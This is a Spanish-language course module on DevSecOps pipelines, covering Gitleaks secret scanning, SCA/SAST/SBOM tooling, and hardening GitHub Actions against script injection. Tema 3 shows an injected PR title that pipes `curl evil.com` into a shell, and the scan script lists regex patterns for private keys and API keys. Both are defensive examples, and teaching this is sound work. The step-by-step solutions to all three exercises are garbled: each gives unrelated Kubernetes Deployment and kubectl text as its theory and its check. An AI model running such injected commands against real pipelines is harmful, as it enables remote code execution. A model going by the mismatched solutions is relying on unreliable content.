# Módulo 4: DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro

**Objetivo:** Implementar y verificar en código o configuración práctica los mecanismos de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro**, comprobando su comportamiento con pruebas reproducibles.

## Aprende construyendo

#### Problema de apertura
Antes de escribir una sola línea de solución sobre **Secret Scanning (Gitleaks) y Push Protection antes de llegar al historial**, imagina que en producción aparece un fallo o cuello de botella ligado directamente a **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro**: ¿qué señal observarías primero para aislar la causa raíz sin adivinar ni romper lo que ya funciona?

#### Marco teórico y modelo mental
Integración Continua (CI) y Entrega/Despliegue Continuo (CD) automatizan compilación, pruebas y empaquetado de artefactos **inmutables** ante cada cambio de código. El principio clave es «construir una sola vez, promover el mismo artefacto» entre entornos cambiando únicamente configuración externa e inyectando secretos de forma segura. En este módulo aplicas exactamente ese principio al trabajar con **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro**.

**Ficha conceptual (las 5 preguntas clave para DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro):**

| Pregunta | Respuesta directa |
|---|---|
| **Qué es** | Modelo técnico y conjunto de mecanismos de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** dentro de `cicd`. |
| **Para qué sirve** | Para diseñar, implementar y depurar soluciones reales de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** en proyectos de cicd. |
| **De dónde sale** | De la arquitectura, especificaciones oficiales y mejores prácticas de `cicd`. |
| **Por qué se aplica aquí** | Porque dominar **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** evita fallos silenciosos, deuda técnica y cuellos de botella en producción. |
| **Cómo se comprueba** | Ejecutando pruebas reproducibles, validando casos borde e inspeccionando la salida o métricas reales de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro**. |


### Tema 1: Secret Scanning (Gitleaks) y Push Protection antes de llegar al historial · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- ejecutar gitleaks en cada pr sobre el rango de commits del pr: Rápido (<15 s) y sin falsos positivos de historial viejo
- activar github secret scanning + push protection en la configuración del repo: Segunda capa del lado servidor
- añadir un chequeo rápido local de secretos en `scripts/check_secretos.sh`: Verificable desde tu portátil

**Problema real:** Un token temporal de prueba se cuela en un PR y nadie lo detecta en la revisión humana.

**Modelo mental:** Activar **Push Protection** en GitHub + **Gitleaks** en CI bloquea credenciales ANTES de que toquen `main`.

#### Cómo funciona

```mermaid
flowchart LR
  Commit["PR con posible token"] --> GL["Gitleaks / Secret Scanning"] -->|"Detecta secreto"| Block["PR bloqueado al instante"]
```

1. **Ejecutar Gitleaks en cada PR sobre el rango de commits del PR:** Rápido (<15 s) y sin falsos positivos de historial viejo.
2. **Activar GitHub Secret Scanning + Push Protection en la configuración del repo:** Segunda capa del lado servidor.
3. **Añadir un chequeo rápido local de secretos en `scripts/check_secretos.sh`:** Verificable desde tu portátil.

#### Conceptos clave
- **Secret Scanning:** Análisis automático de patrones y entropía para detectar claves API, tokens y llaves privadas en código.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `scripts/check_secretos.sh`:

```bash
#!/usr/bin/env bash
set -euo pipefail
if grep -rnE "BEGIN (RSA|OPENSSH) PRIVATE KEY|AKIA[0-9A-Z]{16}|sk_live_" app/ .github/ 2>/dev/null; then
  echo "ALERTA: posible secreto detectado" >&2
  exit 1
fi
echo "Escaneo de secretos: 0 hallazgos"
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
bash scripts/check_secretos.sh
```

Este chequeo rápido corre en milisegundos y sirve de base antes de añadir Gitleaks completo en GitHub Actions.

**Salida esperada:**
```text
Escaneo de secretos: 0 hallazgos
```

> **Trampa común:** Dejar credenciales de prueba reales en archivos `.test.mjs` pensando que los tests no importan.

**Si algo falla:**
- **Regla:** En tests usa siempre cadenas ficticias evidentes (`"token-ficticio-test"`).

#### Ejercicio verificable 1
¿Por qué debe activarse tanto el escaneo en CI (Gitleaks) como Push Protection en el servidor Git?

**Respuesta esperada:** Porque Push Protection frena el secreto antes siquiera de subirlo al repositorio remoto, y CI añade una capa adicional personalizable

</details>

### Tema 2: SCA (dependencias), SAST (código) y generación de SBOM · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- bloquear prs solo ante severidades `high`/`critical` con parche disponible: Evita bloquear entregas por avisos informativos sin solución
- generar un sbom cyclonedx o spdx junto a cada release: Permite responder auditorías Zero-Day en minutos
- automatizar prs de actualización con renovate o dependabot: Mantiene deuda de parches controlada

**Problema real:** Una librería transitiva recibe un CVE crítico (tipo Log4Shell) y nadie sabe qué servicios la usan.

**Modelo mental:** **SCA** (Trivy / `npm audit` / Dependabot) vigila CVEs en dependencias; **SAST** (CodeQL / Semgrep) detecta SQLi, XSS o deserialización insegura en tu código; **SBOM** genera el inventario exacto de cada build.

#### Cómo funciona

```mermaid
flowchart LR
  Code["Tu código"] --> SAST["SAST (CodeQL / Semgrep)"]
  Deps["Lockfile / Imagen"] --> SCA["SCA (Trivy / Dependabot) + SBOM"]
```

1. **Bloquear PRs solo ante severidades `HIGH`/`CRITICAL` con parche disponible:** Evita bloquear entregas por avisos informativos sin solución.
2. **Generar un SBOM CycloneDX o SPDX junto a cada release:** Permite responder auditorías Zero-Day en minutos.
3. **Automatizar PRs de actualización con Renovate o Dependabot:** Mantiene deuda de parches controlada.

#### Conceptos clave
- **SCA (Software Composition Analysis):** Análisis de dependencias de código abierto para detectar vulnerabilidades CVE y licencias incompatibles.
- **SAST:** Análisis estático del código fuente para localizar patrones de vulnerabilidades sin ejecutar la aplicación.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `docs/sast-sca-sbom.md`:

```markdown
# Triada DevSecOps en CI
- **SCA:** Trivy / `npm audit` + Dependabot/Renovate.
- **SAST:** GitHub CodeQL o Semgrep en PRs.
- **SBOM:** `syft` o `trivy image --format cyclonedx` adjunto al release.
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
test -f docs/sast-sca-sbom.md && echo "Triada DevSecOps documentada"
```

Automatizar SCA + SAST + SBOM convierte la seguridad en parte natural del flujo de entrega.

**Salida esperada:**
```text
Triada DevSecOps documentada
```

> **Trampa común:** Activar un escáner con 500 reglas ruidosas bloqueando PRs desde el día uno: el equipo buscará cómo desactivarlo. Empieza con reglas `HIGH`/`CRITICAL` confiables.

**Si algo falla:**
- **Nota:** En GitHub repos públicos CodeQL es gratuito y se integra directo en la pestaña *Security > Code scanning*.

#### Ejercicio verificable 2
¿Qué diferencia clave existe entre un análisis SAST y un análisis SCA en un pipeline DevSecOps?

**Respuesta esperada:** SAST analiza tu propio código fuente buscando fallos de seguridad, mientras SCA audita tus dependencias y librerías de terceros buscando CVEs conocidos

</details>

### Tema 3: Endurecer tus propios workflows CI (inyección de scripts y pinning por SHA) · Intermedio · 40 min

<details open>
<summary><strong>Capa 1 — Lectura</strong></summary>

#### Objetivos
Al terminar este tema sabrás:
- usar siempre `env:` al pasar textos de prs, issues o nombres de rama a scripts `run:`: Neutraliza la inyección de comandos en CI
- fijar actions externas por sha (`uses: org/action@<sha> # v2`): Inmune a secuestro de tags
- revisar la seguridad de tus yaml con `actionlint` o `zizmor`: Linters especializados para GitHub Actions

**Problema real:** Interpolar `${{ github.event.pull_request.title }}` directo dentro de un `run:` permite ejecutar comandos arbitrarios en el runner si un atacante abre un PR con título malicioso (`"; curl evil.com | sh #`).

**Modelo mental:** Dos reglas de hierro para blindar workflows: 1) pasa cualquier dato no confiable de GitHub mediante `env:` (nunca directo en `${{ ... }}` dentro de `run:`), y 2) fija Actions de terceros por su **commit SHA de 40 caracteres**.

#### Cómo funciona

```mermaid
flowchart LR
  Bad["run: echo ${{ github.event.issue.title }} (INYECCIÓN!)"] -.-> Good["env: TITLE: ${{ ... }} -> run: echo \"$TITLE\" (SEGURO)"]
```

1. **Usar siempre `env:` al pasar textos de PRs, issues o nombres de rama a scripts `run:`:** Neutraliza la inyección de comandos en CI.
2. **Fijar Actions externas por SHA (`uses: org/action@<sha> # v2`):** Inmune a secuestro de tags.
3. **Revisar la seguridad de tus YAML con `actionlint` o `zizmor`:** Linters especializados para GitHub Actions.

#### Conceptos clave
- **Script Injection en CI:** Vulnerabilidad que permite ejecutar comandos shell arbitrarios en el runner al interpolar entradas externas de GitHub directo en `run:`.

</details>

<details>
<summary><strong>Capa 2 — Construcción</strong></summary>

#### Implementación paso a paso

Asegúrate de estar dentro de `~/labs/cicd/aurora-ci` y crea o actualiza `docs/hardening-workflows.md`:

```markdown
# Hardening de GitHub Actions
1. `permissions: contents: read` a nivel raíz del workflow.
2. Nunca interpolar `github.event.pull_request.title` ni `head_ref` directo en `run:`; usar `env:`.
3. Fijar acciones externas por commit SHA completo.
4. Evitar `pull_request_target` ejecutando código del fork.
```

Ejecuta en tu terminal dentro de `~/labs/cicd/aurora-ci`:

```bash
test -f docs/hardening-workflows.md && echo "Hardening workflows listo"
```

Estas 4 reglas cubren los ataques reales más frecuentes contra pipelines CI/CD modernos.

**Salida esperada:**
```text
Hardening workflows listo
```

**Trampa común:** Asumir que un título de PR o nombre de rama es texto inofensivo dentro de un bloque `run:`.

**Si algo falla:**
- **Herramienta recomendada:** `zizmor` audita tus `.github/workflows/*.yml` detectando inyecciones, permisos excesivos y `pull_request_target` inseguros.

#### Ejercicio verificable 3
¿Por qué debes pasar `${{ github.event.pull_request.title }}` a través de una variable `env:` en lugar de escribirlo directamente dentro de un comando `run:`?

**Respuesta esperada:** Para evitar vulnerabilidades de inyección de comandos shell si el título del PR contiene comillas o metacaracteres maliciosos

</details>

#### Práctica guiada (predice antes de ejecutar)
Antes de abrir la respuesta o correr el comando/código de **Secret Scanning (Gitleaks) y Push Protection antes de llegar al historial**, escribe en 2 líneas qué resultado exacto esperas obtener y qué cambiaría si alteras el parámetro principal del ejemplo.

<details>
<summary>Comprobar criterio de predicción</summary>

Tu predicción es válida si especifica el estado inicial, la transformación aplicada en **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** y el resultado observable (salida, HTTP status, consulta o traza) antes de verificarlo.

</details>

#### Detecta el error
Un secreto de despliegue (API key o token SSH) aparece escrito en texto plano dentro del archivo `.github/workflows/*.yml` en lugar de `secrets.*`.

#### Procedimiento recomendado antes de programar (DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro)

- **Paso 1 — Modela primero la entrada, el estado y la salida esperada:** Antes de escribir código o comandos, anota qué datos entran, qué invariante debe cumplirse y qué error/caso borde debes evitar.
- **Paso 2 — Construye e instrumenta en incrementos pequeños:** Implementa una pieza verificable a la vez y valida su salida real (test unitario, consola o petición HTTP) antes de añadir la siguiente.
- **Paso 3 — Contrasta con la solución paso a paso:** Si tu salida difiere, revisa el caso de prueba mínimo que falla y compara línea a línea con la solución desplegable.

## Ejercicios propuestos (con solución paso a paso)

#### Ejercicio 1 (Nivel 1 · Básico)
Reproduce el ejemplo principal de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** desde tu terminal en la carpeta viva del curso y verifica la salida real paso a paso.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Reproduce el ejemplo principal de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** desde tu terminal en la carpeta viva del curso y verifica la salida real paso a paso. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** Kubernetes reconcilia el estado deseado mediante controladores declarativos: los `Deployment` gestionan réplicas, los `Service` desacoplan IPs efímeras vía DNS/selectores, y las sondas `readiness`/`liveness` evitan enviar tráfico a pods no listos.
- **Paso 1 · Desarrollo paso a paso:** 1. Confirma tu ruta actual con `pwd` dentro de la carpeta viva del curso.
2. Ejecuta el ejemplo base y valida que termina con código de salida `0`.
3. Modifica un parámetro de entrada y comprueba cómo cambia el resultado observado.
- **Comprobación:** Comprueba el estado con `kubectl get/describe`, eventos del pod y respuesta del endpoint a través del `Service`.

</details>

#### Ejercicio 2 (Nivel 2 · Intermedio)
Provoca de forma controlada un caso de error o entrada límite relacionado con **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** y corrígelo con una validación explícita.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Provoca de forma controlada un caso de error o entrada límite relacionado con **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** y corrígelo con una validación explícita. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** Kubernetes reconcilia el estado deseado mediante controladores declarativos: los `Deployment` gestionan réplicas, los `Service` desacoplan IPs efímeras vía DNS/selectores, y las sondas `readiness`/`liveness` evitan enviar tráfico a pods no listos.
- **Paso 1 · Desarrollo paso a paso:** 1. Introduce un dato inválido (vacío, fuera de rango o mal formateado) y lee el mensaje exacto del error.
2. Añade una comprobación clara antes de ejecutar la operación principal.
3. Re-ejecuta con el caso válido y el caso límite para confirmar comportamiento predecible.
- **Comprobación:** Comprueba el estado con `kubectl get/describe`, eventos del pod y respuesta del endpoint a través del `Service`.

</details>

#### Ejercicio 3 (Nivel 3 · Aplicación)
Automatiza la comprobación del ejemplo principal de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** (mediante prueba unitaria, consulta de verificación o script reproducible) para detectar regresiones al modificar el código.

<details>
<summary>Ver solución paso a paso</summary>

- **Mapa de la pregunta:** **TE DAN:** Automatiza la comprobación del ejemplo principal de **DevSecOps en el pipeline: secretos, SCA, SAST y seguridad de la cadena de suministro** (mediante prueba unitaria, consulta de verificación o script reproducible) para detectar regresiones al modificar el código. **TE PIDEN:** Entregar la implementación, comando o análisis verificado.
- **Regla aplicada y por qué (teoría):** Kubernetes reconcilia el estado deseado mediante controladores declarativos: los `Deployment` gestionan réplicas, los `Service` desacoplan IPs efímeras vía DNS/selectores, y las sondas `readiness`/`liveness` evitan enviar tráfico a pods no listos.
- **Paso 1 · Desarrollo paso a paso:** 1. Define una entrada conocida y su salida exacta esperada.
2. Escribe una aserción o comando de verificación que falle si el resultado diverge.
3. Ejecútalo y confirma que pasa en verde tras tu implementación.
- **Comprobación:** Comprueba el estado con `kubectl get/describe`, eventos del pod y respuesta del endpoint a través del `Service`.

</details>

#### Verificación autónoma (rutas de retorno)
1. **Explicas con tus propias palabras el mecanismo o regla principal sin mirar el texto.** — *Si fallas:* relee el Tema 1 desde el principio.
2. **Reproduces el ejemplo o código principal desde cero y verificas la salida esperada.** — *Si fallas:* revisa [Módulo 3](/curso/cicd/3) para asegurar los requisitos previos.
3. **Resuelves los ejercicios propuestos antes de abrir la solución.** — *Si fallas:* repite el ejemplo paso a paso cambiando los datos de entrada.

#### Puente a la siguiente unidad
Continúa ahora con el [Módulo 5](/curso/cicd/5).
